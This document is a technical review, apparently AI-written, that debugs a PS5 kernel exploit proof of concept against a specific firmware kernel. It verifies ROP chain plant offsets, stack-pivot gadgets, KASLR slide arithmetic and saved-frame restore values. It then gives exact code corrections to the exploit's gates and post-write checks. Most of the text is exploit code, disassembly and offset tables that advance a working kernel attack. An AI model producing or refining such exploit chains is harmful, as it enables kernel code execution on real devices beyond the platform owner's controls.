# Plant mapping and restore-value cross-check (Mistral)

Static cross-check of `galberik-userland/document/en/ps5/src/poc/dce_cap62.js` against `14.22/kernel.elf`. No console action and no source edits.

## Verdict

**(a) Plant mapping: correct for the observed CLEAN frame; no +0x28/+0x30/+0x38 off-by-one.** `CMDW` targets DMA offset `0x34e8`, exactly the offset read as `[S+0x30]`; its 0x10-byte length covers only `[S+0x30]` and `[S+0x38]`. `CMDW2` targets offset `0x30b8`, exactly `C=S-0x400`. The beacon arithmetic for `Sval` and `Cval` is exact.

**(b) Restore values: correct.** With slide `0x562ec8f0`, all three captured RAs subtract to the precise instruction after their expected call sites. They are valid executable-segment addresses, not merely plausible `.text` pointers. The `SAVEDk -> bb(0x34e8+8*k)` formula is also correct for `k=0..10`, including `[S+0x80]` at `k=10`.

**Therefore neither suspected arithmetic/mapping off-by-one explains this panic.** There are, however, three real verification/spec issues below: WOFF is hardcoded rather than located, the post-plant DST diagnostics are stale and use the wrong ENTRY gadget, and the template intentionally restores only 10 of the 11 window qwords (`k=2` becomes `0xC0DE`). The last is a spec deviation but is not consumed on the observed return path.

## 1. Exact plant-target mapping

### Source facts

WOFF is a fixed constant (line 79):

```js
const WOFF = 0x34b8n;        // page3 +0x4b8: the cpu_switch-return saved-RIP ...
```

The BATCH1 read is `src=P, dst=DST, size=DMALEN` (lines 397-402), so a qword read at `DST+x` describes the same mapped offset `P+x`. The plant destinations are (lines 388 and 393):

```js
c.push(st(CMDW  + 0x10n, P + WOFF + 0x30n));
c.push(st(CMDW2 + 0x10n, P + WOFF - 0x400n));
```

The resulting offset algebra is:

| Frame slot | DST read offset | P write offset | Result |
|---|---:|---:|---|
| `[S]` | `0x34b8` | `P+0x34b8` | fixed frame candidate |
| `[S+0x28]` | `0x34e0` | `P+0x34e0` | saved-rbp/self-pointer slot |
| `[S+0x30]` | `0x34e8` | `P+0x34e8` | **CMDW destination** |
| `[S+0x38]` | `0x34f0` | `P+0x34f0` | second and final ENTRY qword |
| `[S+0x80]` | `0x3538` | `P+0x3538` | inclusive saved window end |
| `C=S-0x400` | `0x30b8` | `P+0x30b8` | **CMDW2 destination** |

`ENTRY` was extracted and evaluated from the actual source: **2 cells = 0x10 bytes**. Thus CMDW writes `[S+0x30..S+0x3f]`, not `[S+0x28]` and not a chain beginning at `[S+0x38]`.

`BODY` was likewise extracted and evaluated: **94 cells = 0x2f0 bytes**. CMDW2 therefore writes `C..C+0x2ef`, ending at `S-0x110` exclusive. It does not overlap `[S]`, the saved register area, or the restore window.

For the supplied beacon:

```text
P+WOFF             = 0x6001034b8
CMDW destination   = 0x6001034e8  -> kernel slot S+0x30 = 0xffffff80abc974e8
CMDW2 destination  = 0x6001030b8  -> kernel slot C      = 0xffffff80abc970b8
```

These user VAs are not numerically equal to kernel VAs; the equality is through the stale GPU mapping at the same buffer offset.

### Beacon arithmetic

```text
bb(0x34e0)                 = 0xffffff80abc97530       (content of [S+0x28])
Sval = bb(0x34e0)-0x78     = 0xffffff80abc974b8
Cval = Sval-0x400          = 0xffffff80abc970b8
pageBase = Sval-0x34b8     = 0xffffff80abc94000       (0x4000-aligned)
S offset from pageBase     = 0x34b8
C offset from pageBase     = 0x30b8
rbp-S                      = 0x78
```

This matches the reported `S=ffffff80abc974b8`, `C=ffffff80abc970b8`, and `[S+0x28]=..530` exactly.

The two pivots also use the intended cells:

* ENTRY at `[S+0x30]`: `pop rsp` consumes `[S+0x38]=C`; `ret` consumes `[C]=BODY[0]`.
* Final BODY pivot: `pop rsp` consumes `SVA_MAGIC=S`; `ret` consumes pristine `[S]=0x80e32b24+slide`, leaving `rsp=S+8`.

### Important limitation: there is no dynamic frame locator in this script

Despite the line-26 comment saying “locate scans all,” WOFF is never derived or updated. The CLEAN gate itself uses fixed offsets (lines 422-423):

```js
const sVal = bb(0x34b8), sp80 = bb(0x3538);
const clean = sVal === wantS && sp80 === wantSP80;
```

The full-buffer loop at lines 649-672 only counts PAT/QAT/nonzero/pointer-like qwords; it does not select a frame offset. All restore reads likewise use fixed `0x34xx` offsets.

So the precise claim is: **the script validates a fixed candidate at `0x34b8`, and the observed CLEAN gate plus the call-return addresses below validate that candidate for this run.** It does not independently locate an arbitrary frame elsewhere in P. If a future capture places the frame at another offset, every gate/read/plant offset must move together; changing only CMDW would be wrong.

Also, static offset algebra is not a post-write landing proof. The current script has no fresh `P->DST` read after `iocW/iocW2`; see §4.2.

## 2. The captured RAs are exactly sane slid kernel addresses

The executable LOAD segment is:

```text
0xffffffff80210000 .. 0xffffffff80ef0000 (exclusive), R E
```

Using this boot's slide `0x562ec8f0`:

| Capture | Slid value | Unslid value | Static confirmation |
|---|---|---|---|
| `[S]` | `0xffffffffd711f414` | `0xffffffff80e32b24` | instruction after `call 0x808c1db0` at `0x80e32b1f` |
| `[S+0x30]` | `0xffffffffd7133bb7` | `0xffffffff80e472c7` | instruction after `call 0x80e46fd0` at `0x80e472c2`; here `jmp 0x80e473bd` |
| `[S+0x80]` | `0xffffffffd71339fc` | `0xffffffff80e4710c` | instruction after `call 0x80e47180` at `0x80e47107`; here `mov ebx,eax` |
| `WBUF[0]` | `0xffffffffd678603a` | `0xffffffff8049974a` | `pop rsp; ret` |

The natural resume disassembly confirms the slot layout:

```text
0xffffffff80e32b4a  pop rbx       ; [S+0x08]
0xffffffff80e32b4b  pop r12       ; [S+0x10]
0xffffffff80e32b4d  pop r14       ; [S+0x18]
0xffffffff80e32b4f  pop r15       ; [S+0x20]
0xffffffff80e32b51  pop rbp       ; [S+0x28]
0xffffffff80e32b52  ret           ; [S+0x30]
```

And the downstream epilogue confirms the inclusive window end:

```text
0xffffffff80e473bd  mov eax, r12d
0xffffffff80e473c0  add rsp, 0x18
0xffffffff80e473c4  pop rbx       ; [S+0x50]
0xffffffff80e473c5  pop r12       ; [S+0x58]
0xffffffff80e473c7  pop r13       ; [S+0x60]
0xffffffff80e473c9  pop r14       ; [S+0x68]
0xffffffff80e473cb  pop r15       ; [S+0x70]
0xffffffff80e473cd  pop rbp       ; [S+0x78]
0xffffffff80e473ce  ret           ; [S+0x80]
```

The three captured values being exact call-return addresses in one coherent call chain is strong evidence that both the slide and fixed frame offset are right.

**Address nomenclature correction:** the source and beacon agree that `G_POPRSP=0xffffffff8049974a`. Any plan/context calling `0x80e4603a` the G_POPRSP used here is wrong; 14.22 decodes at that address as `adc ecx,ebp`, not `pop rsp;ret`.

## 3. `Sval`, `Cval`, and SAVED coverage

### Why `K=0x78` is consistent with the actual call frames

`sched_mi_switch_accounting` at `0x80e32a30` starts:

```text
push rbp
mov rbp, rsp
push r15
push r14
push r12
push rbx
...
0xffffffff80e32b1f  call 0xffffffff808c1db0
0xffffffff80e32b24  ...                  ; [S]
```

The caller path has `call 0x80e46fd0` at `0x80e472c2`, whose return address `0x80e472c7` is `[S+0x30]`. Reconstructing the fixed prologue/tail-call frame sizes places the caller's rbp at `S+0x78`; the sched prologue saves that rbp at `[S+0x28]`. Thus:

```text
[S+0x28] = S+0x78  =>  S = [S+0x28]-0x78
```

That is exactly the source's `Sval=bb(0x34e0)-0x78`, and the supplied beacon satisfies it. `Cval=Sval-0x400` then names the same body slot as CMDW2's `P+WOFF-0x400`.

Note the naming trap: `sVal=bb(0x34b8)` in the CLEAN gate is the **content** `[S]` (a kernel RA), whereas `Sval=bb(0x34e0)-0x78` is the **frame's kernel VA**. The beacon's `gate=CLEAN|S=ffffffffd711f414` and later `pivot ... S=ffffff80abc974b8` are therefore different quantities and are consistent.

### SAVED address formula: no off-by-one

Line 464 computes:

```js
restore_pairs.push([off, bb(0x34e8 + k * 8)]);
```

For the specified window this yields exactly:

```text
k=0  -> DST 0x34e8 -> [S+0x30]
k=1  -> DST 0x34f0 -> [S+0x38]
k=2  -> DST 0x34f8 -> [S+0x40]
k=3  -> DST 0x3500 -> [S+0x48]
k=4  -> DST 0x3508 -> [S+0x50]
k=5  -> DST 0x3510 -> [S+0x58]
k=6  -> DST 0x3518 -> [S+0x60]  (r13/TD)
k=7  -> DST 0x3520 -> [S+0x68]
k=8  -> DST 0x3528 -> [S+0x70]
k=9  -> DST 0x3530 -> [S+0x78]
k=10 -> DST 0x3538 -> [S+0x80]  (live RA)
```

The actual BODY template contains SAVED indices **`0,1,3,4,5,6,7,8,9,10`**. Line 368 deliberately substitutes `0xC0DE` for `k=2`:

```js
g(GPC), 0x8n, g(GADD), g(GPC), 0xC0DEn, g(GST), // [S+0x40] marker
```

Consequently `restores=12` is exactly **10 SAVED values + SVA_M30 + SVA**; `nc=1` for C_MAGIC is counted separately. It is not evidence of a damaged scan.

This deviates from the corrected spec's literal “restore all 11 to pristine.” If strict conformance is wanted, the exact template correction is to replace `0xC0DEn` on line 368 with `(SAVED_BASE | 2n)` and remove/update the HITGATE `0xC0DE` sentinel logic; the expected `nr` then becomes 13.

**But this is not a panic mechanism on the observed path.** Original `[S+0x30]=0x80e472c7+slide` jumps directly to `0x80e473bd`; `add rsp,0x18` at `0x80e473c0` skips `[S+0x38]`, `[S+0x40]`, and `[S+0x48]`. The `0xC0DE` at `k=2` is not popped or used as an RA. All live saved registers and `[S+0x80]` are restored.

## 4. Real corrections (verification/robustness, not the observed arithmetic)

### 4.1 ENTRY diagnostics expect the wrong gadget

Actual ENTRY[0] is `G_POPRSP`, and `poc_wbuf_verify` correctly checks that at lines 504-505. But `poc_main` lines 610 and 616 still use `G_LEARAX`:

```js
const wantPL = (G_LEARAX + SLIDE) & 0xffffffffffffffffn; // ENTRY[0] = G_LEARAX (pivot)
```

That makes `entryOK`/HITGATE and the TERMCHK “chain landed” expectation false-negative even after a correct plant. Exact correction: change both line-610 and line-616 expectations from `G_LEARAX + SLIDE` to `G_POPRSP + SLIDE`, and update the printed gadget name/comment accordingly. `BODY0=G_LEARAX` remains correct for BODY[0].

### 4.2 Post-plant DST checks read the old BATCH1 capture

BATCH1 reads `P->DST`; BATCH3 only submits `iocW/iocW2` (`P` writes) and never refreshes DST. Nevertheless HITGATE/PLANTCHK later treat `bb(0x34e8)` and `bb(0x30b8)` in DST as post-plant readback. Those checks cannot prove that CMDW/CMDW2 landed.

Exact correction: in a no-wake verification pass, submit a fresh `src=P, dst=DST, size=DMALEN` read **after** `iocW/iocW2` and after GPU write settlement, allow the read to complete, and only then compare DST `0x34e8/0x34f0` and `0x30b8...` against the patched WBUF image. Until that exists, describe these beacons as stale-capture diagnostics, not plant verification. This does not alter the pre-plant restore values, which are correctly captured before the write.

### 4.3 Gate hardening

The observed run has the expected `[S+0x30]`, but the CLEAN gate does not require it. Since the `0xC0DE`-skip argument and natural epilogue assume the `0x80e472c7` path, add:

```js
const sp30 = bb(0x34e8);
const wantSP30 = (0xffffffff80e472c7n + SLIDE) & 0xffffffffffffffffn;
const clean = sVal === wantS && sp30 === wantSP30 && sp80 === wantSP80;
```

Also, the template gate currently rejects only `nc===0 || nr===0`; a partial placeholder scan can pass. For the current template require `nc===1 && nr===12` (or `nr===13` after restoring k2), and ideally read back every patched WBUF qword before submission.

## Bottom line

Do **not** “fix” WOFF by moving ENTRY to `+0x28` or `+0x38`, and do **not** change the SAVED endpoint: the current `+0x30`, `C=S-0x400`, `K=0x78`, and `k=0..10` address arithmetic all check out against both the beacon and 14.22 disassembly. The useful next evidence is a **fresh post-plant P->DST readback**, not another adjustment of these offsets.
